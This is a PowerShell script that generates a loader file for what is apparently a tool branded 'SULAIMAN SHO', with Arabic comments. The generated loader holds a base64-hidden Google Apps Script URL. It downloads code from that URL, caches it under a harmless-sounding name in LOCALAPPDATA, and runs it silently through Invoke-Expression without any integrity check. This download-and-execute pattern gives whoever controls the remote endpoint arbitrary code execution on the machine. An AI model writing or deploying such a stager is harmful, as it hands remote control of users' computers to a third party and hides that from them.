$GoogleProxyUrl = "https://script.google.com/macros/s/AKfycbxoru23RzPe3RdT3wd7-wAZFBV_sFLHbR5UuPnB10hD29Ruwkx0EcKxHWjjS_PLeT_RRQ/exec"
$CurrentVer = "1.0.0.0"
$B64Proxy = [Convert]::ToBase64String([System.Text.Encoding]::UTF8.GetBytes($GoogleProxyUrl.Trim()))

$LoaderContent = @"
[Net.ServicePointManager]::SecurityProtocol = 3072
try {
    `$p = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String('$B64Proxy')).Trim()
    `$cache = "`$env:LOCALAPPDATA\temp_webdev_builder.ps1"
    
    `$wc = New-Object System.Net.WebClient
    `$wc.Proxy = `$null
    `$wc.Encoding = [System.Text.Encoding]::UTF8
    `$wc.Headers.Add("User-Agent", "Mozilla/5.0")

    `$rawV = `$wc.DownloadString(("{0}?action=version" -f `$p))
    `$parts = `$rawV.Split('|')
    
    if (`$parts.Count -ge 2) {
        `$v = `$parts[0].Trim()
        `$downloadLink = `$parts[1].Trim()

        if (`$v -ne '$CurrentVer') {
            # تعريف المتغيرات التي تطلبها الواجهة (latestVer و dynamicLink)
            `$latestVer = `$v
            `$dynamicLink = `$downloadLink
            
            # تحميل وتشغيل الواجهة
            `$uiCode = `$wc.DownloadString(("{0}?action=ui" -f `$p))
            Invoke-Expression `$uiCode | Out-Null
        }
    }

    if (Test-Path `$cache) {
        Invoke-Expression (Get-Content `$cache -Raw) | Out-Null
    } else {
        `$c = `$wc.DownloadString(("{0}?action=main" -f `$p))
        if (![string]::IsNullOrWhiteSpace(`$c)) {
            `$c | Set-Content `$cache -Encoding UTF8
            Invoke-Expression `$c | Out-Null
        }
    }
} catch {
    Add-Type -AssemblyName System.Windows.Forms
    `$msg = "فشل الاتصال بسبب: " + `$_.Exception.Message
    [System.Windows.Forms.MessageBox]::Show(`$msg, "SULAIMAN SHO")
}
"@

$Path = Join-Path $PWD "FinalLoader.ps1"
[System.IO.File]::WriteAllText($Path, $LoaderContent, [System.Text.Encoding]::UTF8)